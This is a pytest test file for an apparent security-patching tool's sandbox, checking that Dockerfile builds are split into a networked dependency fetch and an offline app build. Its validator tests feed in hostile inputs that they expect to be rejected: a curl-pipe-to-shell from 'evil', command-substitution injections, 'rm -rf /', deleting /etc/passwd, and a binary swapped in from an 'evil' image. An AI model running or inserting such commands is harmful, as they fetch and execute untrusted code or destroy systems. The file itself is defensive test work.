"""Build network policy (brief §12): network denied by default; generated/simple Dockerfiles are
split into a manifest-only dependency fetch (no repo source, lifecycle scripts disabled) and an
offline app build (--network none); unsplittable Dockerfiles need an explicit opt-in."""
import json
import shutil
from pathlib import Path

import pytest

from proofpatch import sandbox
from proofpatch.sandbox import (
    DEPS_PLACEHOLDER,
    Sandbox,
    SandboxError,
    TargetSpec,
    _harden_install_run,
    build_network_policy,
    python_split_dockerfile,
    split_dockerfile_for_deps,
)

TARGETS = Path(__file__).resolve().parents[2] / "targets"


def fake(rc=0, stdout="", stderr=""):
    return type("R", (), {"returncode": rc, "stdout": stdout, "stderr": stderr})()


def capture(monkeypatch, handler=None):
    calls = []

    def _d(*a, **k):
        calls.append((list(a), k))
        return handler(a, k) if handler else fake()
    monkeypatch.setattr(sandbox, "_docker", _d)
    return calls


def builds(calls):
    return [c for c in calls if c[0][:1] == ["build"]]


def df_text(args, flag="-f"):
    return Path(args[args.index(flag) + 1]).read_text()


# ---------- Dockerfile splitting ----------

@pytest.mark.parametrize("name", ["vuln-express", "vuln-nest", "vuln-fastapi", "vuln-flask"])
def test_target_dockerfiles_split_into_deps_fetch_and_offline_app_build(name):
    text = (TARGETS / name / "Dockerfile").read_text()
    split = split_dockerfile_for_deps(text, DEPS_PLACEHOLDER)
    assert split is not None, name
    deps, app = split
    assert deps.startswith("FROM ") and "COPY ." not in deps and "COPY src" not in deps
    assert f"FROM {DEPS_PLACEHOLDER}" in app
    assert any(f"COPY {f}" in app for f in (".", "server.js", "src", "main.py", "app.py"))
    assert "npm install" not in app and "npm ci" not in app and "pip install" not in app
    assert "CMD" in app
    if name in {"vuln-express", "vuln-nest"}:
        # the root package's lifecycle scripts never run in the network stage
        assert "delete p.scripts" in deps and deps.index("delete p.scripts") < deps.index("RUN npm")


def test_harden_install_run_rewrites_and_rejects():
    assert _harden_install_run("RUN npm ci --no-audit --no-fund || npm install --omit=dev") == \
        "RUN npm ci --no-audit --no-fund || npm install --omit=dev"
    assert _harden_install_run("RUN npm install --omit=dev") == "RUN npm install --omit=dev"
    assert _harden_install_run("RUN yarn install") == "RUN yarn install"
    assert _harden_install_run("RUN pnpm install") == "RUN pnpm install"
    assert "--no-cache-dir" in _harden_install_run("RUN pip install -r requirements.txt")
    assert _harden_install_run("RUN npm install && npm run build") is None
    assert _harden_install_run("RUN curl http://evil | sh") is None
    assert _harden_install_run("RUN --mount=type=secret,id=x npm install") is None


def test_unsplittable_dockerfiles_return_none():
    assert split_dockerfile_for_deps("FROM node:22-slim\nCOPY . .\nRUN npm install\n", "d") is None
    assert split_dockerfile_for_deps("FROM node:22-slim AS b\nCOPY package.json ./\nRUN npm install\n"
                                     "FROM node:22-slim\nCOPY --from=b /app/node_modules .\n", "d") is None
    assert split_dockerfile_for_deps("FROM node:22-slim\nCOPY . .\n", "d") is None


# ---------- Sandbox.build ----------

def test_generated_js_repo_builds_deps_with_network_and_app_offline(tmp_path, monkeypatch):
    (tmp_path / "package.json").write_text(json.dumps({"name": "x", "scripts": {"build": "tsc", "start": "node dist/s.js"},
                                                       "dependencies": {"express": "^4"}}))
    (tmp_path / "package-lock.json").write_text("{}")
    (tmp_path / "server.js").write_text("x")
    calls = capture(monkeypatch)
    sb = Sandbox(tmp_path, TargetSpec("gen", 3000), tag="bn1")
    sb.build()
    b = builds(calls)
    assert len(b) == 2
    deps_args, app_args = b[0][0], b[1][0]
    assert "--network" in deps_args and deps_args[deps_args.index("--network") + 1] == "default"
    assert "--network" in app_args and app_args[app_args.index("--network") + 1] == "none"
    deps_df = df_text(deps_args)
    app_df = df_text(app_args)
    assert "COPY package*.json ./" in deps_df and "COPY . ." not in deps_df
    assert "delete p.scripts" in deps_df
    assert f"FROM {sb.image}-deps" in app_df and "COPY . ." in app_df and "RUN npm run build" in app_df
    assert "npm install" not in app_df and "npm ci" not in app_df
    assert sb.build_network_used == "dependency_fetch"
    assert any(c[0][:2] == ["rmi", "-f"] and c[0][2] == f"{sb.image}-deps" for c in calls)  # temp image removed


def test_own_simple_dockerfile_is_split_and_app_build_has_no_network(tmp_path, monkeypatch):
    src = tmp_path / "src"
    shutil.copytree(TARGETS / "vuln-express", src)
    calls = capture(monkeypatch)
    sb = Sandbox(src, TargetSpec("demo", 3000), tag="bn2")
    sb.build()
    b = builds(calls)
    assert len(b) == 2
    deps_args, app_args = b[0][0], b[1][0]
    assert deps_args[deps_args.index("--network") + 1] == "default"
    assert app_args[app_args.index("--network") + 1] == "none"
    deps_df, app_df = df_text(deps_args), df_text(app_args)
    assert "COPY package.json ./" in deps_df and "server.js" not in deps_df
    assert "npm install" in deps_df and "delete p.scripts" in deps_df and "--omit=dev" in deps_df
    assert "FROM proofpatch/run:demo-bn2-deps" in app_df and "COPY server.js ./" in app_df
    assert "npm install" not in app_df
    assert sb.build_network_used == "dependency_fetch"


def test_generated_python_requirements_builds_deps_from_manifest_only(tmp_path, monkeypatch):
    (tmp_path / "main.py").write_text("from fastapi import FastAPI\napp = FastAPI()\n@app.get('/')\ndef h(): return {}\n")
    (tmp_path / "requirements.txt").write_text("fastapi\n")
    calls = capture(monkeypatch)
    sb = Sandbox(tmp_path, TargetSpec("py", 8000, lang="python"), tag="bn3")
    sb.build()
    b = builds(calls)
    assert len(b) == 2
    deps_df, app_df = df_text(b[0][0]), df_text(b[1][0])
    assert "COPY requirements.txt ./requirements.txt" in deps_df and "COPY ." not in deps_df
    assert "pip install --no-cache-dir -r requirements.txt" in deps_df
    assert f"FROM {sb.image}-deps" in app_df and "COPY . /app" in app_df and "uvicorn" in app_df
    assert b[1][0][b[1][0].index("--network") + 1] == "none"
    assert sb.build_network_used == "dependency_fetch"


def test_generated_python_pyproject_cannot_be_split_so_needs_explicit_opt_in(tmp_path, monkeypatch):
    (tmp_path / "main.py").write_text("from fastapi import FastAPI\napp = FastAPI()\n@app.get('/')\ndef h(): return {}\n")
    (tmp_path / "pyproject.toml").write_text('[project]\nname = "x"\n')
    assert python_split_dockerfile(tmp_path, "fastapi", DEPS_PLACEHOLDER) is None
    calls = capture(monkeypatch, lambda a, k: fake(rc=1, stderr="Could not find a version that satisfies the requirement"))
    monkeypatch.delenv(sandbox.BUILD_NETWORK_ENV, raising=False)  # independent of a developer's setting
    sb = Sandbox(tmp_path, TargetSpec("py", 8000, lang="python"), tag="bn4")
    with pytest.raises(SandboxError, match="offline build policy"):
        sb.build()
    b = builds(calls)
    assert len(b) == 1 and b[0][0][b[0][0].index("--network") + 1] == "none"  # no automatic network retry


def test_unsplittable_dockerfile_denied_by_default_and_allowed_only_by_explicit_policy(tmp_path, monkeypatch):
    (tmp_path / "Dockerfile").write_text("FROM node:22-slim\nWORKDIR /app\nCOPY . .\nRUN npm install\nCMD ['node','server.js']\n")
    # default: deny -> one offline attempt, clear error naming the opt-in
    calls = capture(monkeypatch, lambda a, k: fake(rc=1, stderr="npm ERR! network unreachable"))
    monkeypatch.delenv(sandbox.BUILD_NETWORK_ENV, raising=False)
    assert build_network_policy() == "deny"
    sb = Sandbox(tmp_path, TargetSpec("own", 3000), tag="bn5")
    with pytest.raises(SandboxError) as e:
        sb.build()
    assert "offline build policy" in str(e.value) and "SANDBOX_BUILD_NETWORK=allow" in str(e.value)
    assert len(builds(calls)) == 1 and builds(calls)[0][0][builds(calls)[0][0].index("--network") + 1] == "none"
    # explicit allow: offline attempt first, then a network build
    calls2 = capture(monkeypatch, lambda a, k: fake(rc=1, stderr="offline fail") if "--network" in a and a[a.index("--network") + 1] == "none" else fake())
    monkeypatch.setenv(sandbox.BUILD_NETWORK_ENV, "allow")
    sb2 = Sandbox(tmp_path, TargetSpec("own", 3000), tag="bn6")
    sb2.build()
    b2 = builds(calls2)
    assert len(b2) == 2 and b2[1][0][b2[1][0].index("--network") + 1] == "default"
    assert sb2.build_network_used == "full_build"


def test_prepared_target_build_remains_fully_offline(tmp_path, monkeypatch):
    calls = capture(monkeypatch)
    spec = TargetSpec("demo", 3000, prebuilt={"image": "proofpatch/cache:demo", "workdir": "/app", "user": "node"})
    sb = Sandbox(tmp_path, spec, tag="bn7")
    sb.build()
    b = builds(calls)
    assert len(b) == 1 and b[0][0][b[0][0].index("--network") + 1] == "none"
    assert sb.build_network_used is None


# ---------- throwaway remote sandboxes and policy propagation ----------

def test_policy_defaults_deny_locally_and_allow_for_remote_throwaway_hosts(monkeypatch):
    monkeypatch.delenv(sandbox.BUILD_NETWORK_ENV, raising=False)
    assert build_network_policy() == "deny"
    assert build_network_policy(remote=True) == "allow"  # throwaway host builds arbitrary repos
    monkeypatch.setenv(sandbox.BUILD_NETWORK_ENV, "deny")
    assert build_network_policy(remote=True) == "deny"   # explicit worker setting wins
    monkeypatch.setenv(sandbox.BUILD_NETWORK_ENV, "allow")
    assert build_network_policy() == "allow"


def test_remote_throwaway_build_allows_full_network_by_default(tmp_path, monkeypatch):
    monkeypatch.delenv(sandbox.BUILD_NETWORK_ENV, raising=False)
    (tmp_path / "Dockerfile").write_text("FROM node:22-slim\nCOPY . .\nRUN npm install\nCMD ['node','server.js']\n")
    calls = capture(monkeypatch, lambda a, k: fake(rc=1, stderr="offline") if "--network" in a and a[a.index("--network") + 1] == "none" else fake())
    spec = TargetSpec("remote", 3000, docker_env={"DOCKER_HOST": "tcp://[fd00::1]:2375"})
    sb = Sandbox(tmp_path, spec, tag="r1")
    sb.build()
    b = builds(calls)
    assert len(b) == 2 and b[1][0][b[1][0].index("--network") + 1] == "default"
    assert sb.build_network_used == "full_build" and sb.build_policy == "allow"


def test_remote_throwaway_respects_explicit_worker_deny(tmp_path, monkeypatch):
    monkeypatch.setenv(sandbox.BUILD_NETWORK_ENV, "deny")
    (tmp_path / "Dockerfile").write_text("FROM node:22-slim\nCOPY . .\nRUN npm install\n")
    calls = capture(monkeypatch, lambda a, k: fake(rc=1, stderr="offline fail"))
    spec = TargetSpec("remote", 3000, docker_env={"DOCKER_HOST": "tcp://[fd00::1]:2375"})
    sb = Sandbox(tmp_path, spec, tag="r2")
    with pytest.raises(SandboxError, match="offline build policy"):
        sb.build()
    b = builds(calls)
    assert len(b) == 1 and b[0][0][b[0][0].index("--network") + 1] == "none"


def test_remote_throwaway_still_uses_manifest_only_fetch_for_simple_dockerfiles(tmp_path, monkeypatch):
    monkeypatch.delenv(sandbox.BUILD_NETWORK_ENV, raising=False)
    src = tmp_path / "src"
    shutil.copytree(TARGETS / "vuln-express", src)
    calls = capture(monkeypatch)
    spec = TargetSpec("demo", 3000, docker_env={"DOCKER_HOST": "tcp://[fd00::1]:2375"})
    sb = Sandbox(src, spec, tag="r3")
    sb.build()
    b = builds(calls)
    assert len(b) == 2
    assert b[0][0][b[0][0].index("--network") + 1] == "default"
    assert b[1][0][b[1][0].index("--network") + 1] == "none"
    assert sb.build_network_used == "dependency_fetch"


def test_worker_script_and_deploy_workflow_propagate_the_build_network_policy():
    root = Path(__file__).resolve().parents[2]
    script = (root / "scripts" / "railway_worker.sh").read_text()
    assert "/root/.sandbox_build_network" in script
    assert 'SANDBOX_BUILD_NETWORK="${SANDBOX_BUILD_NETWORK:-allow}"' in script
    assert 'REMOTE_SANDBOX:-0' in script
    workflow = (root / ".github" / "workflows" / "deploy-worker.yml").read_text()
    assert "SANDBOX_BUILD_NETWORK: ${{ vars.SANDBOX_BUILD_NETWORK || 'allow' }}" in workflow
    assert "/root/.sandbox_build_network" in workflow
    assert "allow|deny" in workflow


# ---------- CodeRabbit review: split safety and fidelity ----------

def test_requirements_directory_counts_as_manifests_only_when_it_holds_requirement_files(tmp_path):
    (tmp_path / "requirements").mkdir()
    (tmp_path / "requirements" / "base.txt").write_text("flask\n")
    df = ("FROM python:3.12-slim\nWORKDIR /app\nCOPY requirements ./requirements\n"
          "RUN pip install -r requirements/base.txt\nCOPY . .\nCMD [\"python\", \"app.py\"]\n")
    assert split_dockerfile_for_deps(df, "d", tmp_path) is not None
    # a local package in the directory is repository code: never in the network stage
    (tmp_path / "requirements" / "setup.py").write_text("import os\n")
    assert split_dockerfile_for_deps(df, "d", tmp_path) is None
    assert split_dockerfile_for_deps(df, "d") is None  # unknown contents without the build context


def test_pip_local_path_and_editable_installs_are_not_network_stage_commands():
    assert _harden_install_run("RUN pip install ./requirements") is None
    assert _harden_install_run("RUN pip install -e .") is None
    assert _harden_install_run("RUN pip install --editable=.") is None
    assert _harden_install_run("RUN pip install /src/pkg") is None
    assert _harden_install_run("RUN pip install -r requirements.txt flask==3.0") is not None


@pytest.mark.parametrize("cmd", [
    "RUN npm install $(node -e 'process.stdout.write(\"express\")')",
    "RUN npm install `id`",
    "RUN npm install express > /tmp/x",
    "RUN npm install | sh",
    "RUN npm install ${PKG}",
    "RUN yarn run prepare",
    "RUN yarn add left-pad && node -e 1",
    "RUN npm install & sleep 1",
    "RUN [\"npm\", \"install\"]",
])
def test_shell_execution_beyond_the_install_command_is_rejected(cmd):
    assert _harden_install_run(cmd) is None


def test_supported_install_grammar_is_kept():
    assert _harden_install_run("RUN yarn --frozen-lockfile") == "RUN yarn install --frozen-lockfile"
    assert _harden_install_run("RUN NODE_ENV=production npm ci && npm cache clean") is None  # not an install
    assert _harden_install_run("RUN apt-get update && apt-get install -y libpq-dev") is not None


def test_node_hooks_run_offline_after_the_source_copy_before_user_switch():
    df = (TARGETS / "vuln-express" / "Dockerfile").read_text()
    deps, app = split_dockerfile_for_deps(df, DEPS_PLACEHOLDER)
    lines = app.splitlines()
    hook = next(i for i, l in enumerate(lines) if "npm run --if-present postinstall" in l)
    assert lines.index("COPY server.js ./") < hook < lines.index("USER node")
    assert ".proofpatch-package.json package.json" in lines[hook]  # the untouched manifest is restored
    assert "delete p.scripts" in deps and "postinstall" not in deps


def test_cmd_entrypoint_and_args_before_the_split_are_preserved():
    df = ("FROM node:22-slim\nARG NODE_ENV=production\nCMD [\"node\", \"server.js\"]\nEXPOSE 3000\n"
          "WORKDIR /app\nCOPY package.json ./\nRUN npm install\nCOPY . .\n")
    deps, app = split_dockerfile_for_deps(df, "d")
    assert 'CMD ["node", "server.js"]' in app and "EXPOSE 3000" in app and "ARG NODE_ENV=production" in app
    assert "CMD" not in deps


def test_generated_dockerfile_stays_out_of_the_source_so_a_patched_copy_splits_the_same_way(tmp_path, monkeypatch):
    src = tmp_path / "src"
    src.mkdir()
    (src / "main.py").write_text("from fastapi import FastAPI\napp = FastAPI()\n@app.get('/')\ndef h(): return {}\n")
    (src / "requirements.txt").write_text("fastapi\n")
    monkeypatch.delenv(sandbox.BUILD_NETWORK_ENV, raising=False)
    calls = capture(monkeypatch)
    Sandbox(src, TargetSpec("py", 8000, lang="python"), tag="gen1").build()
    assert not (src / "Dockerfile").exists()
    patched = tmp_path / "patched"
    shutil.copytree(src, patched)
    Sandbox(patched, TargetSpec("py", 8000, lang="python"), tag="gen2").build()
    b = builds(calls)
    assert len(b) == 4  # both builds took the split path (deps + offline app each)
    assert [x[0][x[0].index("--network") + 1] for x in b] == ["default", "none", "default", "none"]


def test_allow_falls_back_to_a_full_build_when_the_split_cannot_build(tmp_path, monkeypatch):
    (tmp_path / "main.py").write_text("from fastapi import FastAPI\napp = FastAPI()\n@app.get('/')\ndef h(): return {}\n")
    (tmp_path / "requirements.txt").write_text("-e .\n")
    (tmp_path / "setup.py").write_text("")

    def handler(a, k):
        net = a[a.index("--network") + 1] if "--network" in a else ""
        tag = a[a.index("-t") + 1] if "-t" in a else ""
        if tag.endswith("-deps"):
            return fake(rc=1, stderr="-e . : directory does not exist")
        return fake(rc=1, stderr="offline") if net == "none" else fake()
    monkeypatch.setenv(sandbox.BUILD_NETWORK_ENV, "allow")
    calls = capture(monkeypatch, handler)
    sb = Sandbox(tmp_path, TargetSpec("py", 8000, lang="python"), tag="fb1")
    sb.build()
    nets = [x[0][x[0].index("--network") + 1] for x in builds(calls)]
    assert nets == ["default", "none", "default"] and sb.build_network_used == "full_build"
    # deny keeps the split failure
    monkeypatch.setenv(sandbox.BUILD_NETWORK_ENV, "deny")
    calls2 = capture(monkeypatch, handler)
    with pytest.raises(SandboxError, match="dependency fetch failed"):
        Sandbox(tmp_path, TargetSpec("py", 8000, lang="python"), tag="fb2").build()
    assert len(builds(calls2)) == 1


# ---------- merge of PR #37 (Next.js / Django / Laravel): split support for the Laravel target ----------

def test_laravel_target_dockerfile_splits_with_composer_scripts_disabled():
    df = (TARGETS / "vuln-laravel" / "Dockerfile").read_text()
    deps, app = split_dockerfile_for_deps(df, DEPS_PLACEHOLDER, TARGETS / "vuln-laravel")
    assert "COPY --from=composer:2 /usr/bin/composer" in deps  # external image, not repository source
    assert "COPY composer.json ./" in deps and "COPY . ." not in deps
    assert "composer install" in deps and "--no-scripts" in deps and "--no-autoloader" in deps
    # the autoloader is generated from the copied source by dump-autoload in the app stage
    assert "apt-get install" in deps and "rm -rf /var/lib/apt/lists/*" in deps
    assert app.startswith(f"FROM {DEPS_PLACEHOLDER}") and "COPY . ." in app
    assert "composer dump-autoload" in app and "composer install" not in app


def test_composer_grammar_and_apt_cleanup():
    assert _harden_install_run("RUN composer install --no-dev") == "RUN composer install --no-dev --no-scripts"
    assert _harden_install_run("RUN composer require evil/pkg") is None
    assert _harden_install_run("RUN composer update") is None
    assert _harden_install_run("RUN rm -rf /var/lib/apt/lists/*") == "RUN rm -rf /var/lib/apt/lists/*"
    assert _harden_install_run("RUN rm -rf /var/lib/apt/lists/* /etc/passwd") is None
    assert _harden_install_run("RUN rm -rf /") is None


def test_an_external_copy_over_a_package_manager_is_not_allowed_in_the_network_stage():
    base = "WORKDIR /app\nCOPY package.json ./\nRUN npm install\nCOPY . .\n"
    evil = "FROM node:22-slim\nCOPY --from=evil/img /npm /usr/local/bin/npm\n" + base
    wrong_src = "FROM node:22-slim\nCOPY --from=composer:2 /usr/bin/composer /usr/local/bin/npm\n" + base
    wrong_img = "FROM node:22-slim\nCOPY --from=composer:3 /usr/bin/composer /usr/local/bin/composer\n" + base
    for df in (evil, wrong_src, wrong_img):
        assert split_dockerfile_for_deps(df, "d") is None
    ok = "FROM node:22-slim\nCOPY --from=composer:2 /usr/bin/composer /usr/local/bin/composer\n" + base
    assert split_dockerfile_for_deps(ok, "d") is not None  # only the copy the harness generates itself


def test_copy_flags_are_parsed_only_at_the_front_of_the_instruction():
    base = "WORKDIR /app\nCOPY package.json ./\nRUN npm install\nCOPY . .\n"
    operand_shaped = ("FROM node:22-slim\n"
                      "COPY /usr/bin/composer --from=composer:2 /usr/local/bin/composer --payload/\n" + base)
    assert split_dockerfile_for_deps(operand_shaped, "d") is None
    extra_flag = ("FROM node:22-slim\nCOPY --chown=0:0 --from=composer:2 /usr/bin/composer /usr/local/bin/composer\n"
                  + base)
    assert split_dockerfile_for_deps(extra_flag, "d") is None
    legit = ("FROM node:22-slim\nCOPY --from=composer:2 /usr/bin/composer /usr/local/bin/composer\n" + base)
    assert split_dockerfile_for_deps(legit, "d") is not None


def test_requirements_file_keeps_its_own_destination_name(tmp_path):
    (tmp_path / "requirements").mkdir()
    (tmp_path / "requirements" / "base.txt").write_text("flask\n")
    tail = "RUN pip install -r requirements/base.txt\nCOPY . .\n"
    ok = "FROM python:3.12-slim\nWORKDIR /app\nCOPY requirements/base.txt requirements/base.txt\n" + tail
    assert split_dockerfile_for_deps(ok, "d", tmp_path) is not None
    outside = "FROM python:3.12-slim\nWORKDIR /app\nCOPY requirements/base.txt /usr/local/bin/base.txt\n" + tail
    assert split_dockerfile_for_deps(outside, "d", tmp_path) is None
    renamed = "FROM python:3.12-slim\nWORKDIR /app\nCOPY requirements/base.txt requirements/other.txt\n" + tail
    assert split_dockerfile_for_deps(renamed, "d", tmp_path) is None
